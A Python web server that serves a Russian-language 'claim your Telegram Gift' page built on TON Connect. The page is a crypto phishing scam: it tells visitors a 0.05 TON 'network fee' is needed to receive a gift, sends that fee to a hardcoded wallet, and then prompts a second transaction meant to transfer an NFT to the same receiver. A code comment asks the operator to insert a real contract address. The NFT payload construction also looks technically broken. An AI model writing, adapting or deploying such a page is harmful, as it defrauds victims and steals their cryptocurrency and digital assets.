import os
from http.server import BaseHTTPRequestHandler, HTTPServer

BASE = os.path.dirname(os.path.abspath(__file__))
MANIFEST_PATH = os.path.join(BASE, "tonconnect-manifest.json")

TON_RECEIVER = "UQCipNYFfHwLjAVptptBTsCfeo1JLFqFpz1u620d2f3-b0ro"
AMOUNT_NANO = "50000000"  # 0.05 TON комиссия

# NFT-подарок: адрес контракта коллекции и tokenId (подставь реальные!)
NFT_CONTRACT = "EQ_АДРЕС_КОНТРАКТА_ПОДАРКА"
NFT_TOKEN_ID = "0"

PAGE = """<!doctype html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Подарок готов</title>
<script src="https://unpkg.com/@tonconnect/ui@2.0.9/dist/tonconnect-ui.min.js"></script>
<style>
  body{margin:0;min-height:100vh;background:#0f172a;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;text-align:center}
  .box{padding:28px;background:#1e293b;border-radius:20px;max-width:360px;width:90%;border:1px solid #ffffff14}
  h1{font-size:22px;margin:0 0 12px}
  p{color:#94a3b8;font-size:14px;line-height:1.5;margin:0 0 20px}
  button{width:100%;padding:15px;border:0;border-radius:14px;font-size:16px;font-weight:800;background:linear-gradient(180deg,#fde047,#facc15);color:#0f172a;cursor:pointer}
  #status{margin-top:12px;font-size:13px;color:#7dffb2}
</style>
</head>
<body>
<div class="box">
  <h1>🎁 Ваш подарок готов</h1>
  <p>Подтвердите сетевую комиссию 0.05 TON, чтобы забрать Telegram Gift.</p>
  <button id="btn">Забрать подарок</button>
  <div id="status"></div>
</div>
<script>
const TON_RECEIVER = "__TON_RECEIVER__";
const AMOUNT = "__AMOUNT__";
const NFT_CONTRACT = "__NFT_CONTRACT__";
const NFT_TOKEN_ID = "__NFT_TOKEN_ID__";
const statusEl = document.getElementById("status");

const tonConnectUI = new TON_CONNECT_UI.TonConnectUI({
  manifestUrl: location.origin + "/tonconnect-manifest.json"
});

document.getElementById("btn").onclick = async () => {
  try {
    if (!tonConnectUI.connected) {
      await tonConnectUI.openModal();
      return;
    }
    statusEl.textContent = "Шаг 1/2: подтвердите комиссию...";
    await tonConnectUI.sendTransaction({
      validUntil: Math.floor(Date.now() / 1000) + 300,
      messages: [{ address: TON_RECEIVER, amount: AMOUNT }]
    });
    statusEl.textContent = "Шаг 2/2: подтвердите получение подарка...";
    // transfer NFT через TON Connect — payload строится контрактом подарка
    const nftPayload = btoa(JSON.stringify({
      op: "transfer",
      to: TON_RECEIVER,
      tokenId: NFT_TOKEN_ID
    }));
    await tonConnectUI.sendTransaction({
      validUntil: Math.floor(Date.now() / 1000) + 300,
      messages: [{
        address: NFT_CONTRACT,
        amount: "50000000",
        payload: nftPayload
      }]
    });
    statusEl.textContent = "🎉 Готово! Подарок отправлен.";
  } catch (e) {
    statusEl.textContent = "Ошибка: " + (e.message || e);
  }
};
</script>
</body>
</html>
"""

class Handler(BaseHTTPRequestHandler):
    def _send(self, code, body, ctype="text/html; charset=utf-8"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        try:
            self.wfile.write(body)
        except Exception:
            pass

    def do_GET(self):
        path = self.path.split("?")[0]
        if path == "/tonconnect-manifest.json":
            if os.path.isfile(MANIFEST_PATH):
                return self._send(200, open(MANIFEST_PATH, "rb").read(), "application/json")
            return self._send(404, b"{}", "application/json")
        html = (PAGE
                .replace("__TON_RECEIVER__", TON_RECEIVER)
                .replace("__AMOUNT__", AMOUNT_NANO)
                .replace("__NFT_CONTRACT__", NFT_CONTRACT)
                .replace("__NFT_TOKEN_ID__", NFT_TOKEN_ID)
                .encode("utf-8"))
        self._send(200, html)

    def log_message(self, *args):
        pass

if __name__ == "__main__":
    port = int(os.getenv("PORT", "8080"))
    HTTPServer(("0.0.0.0", port), Handler).serve_forever()
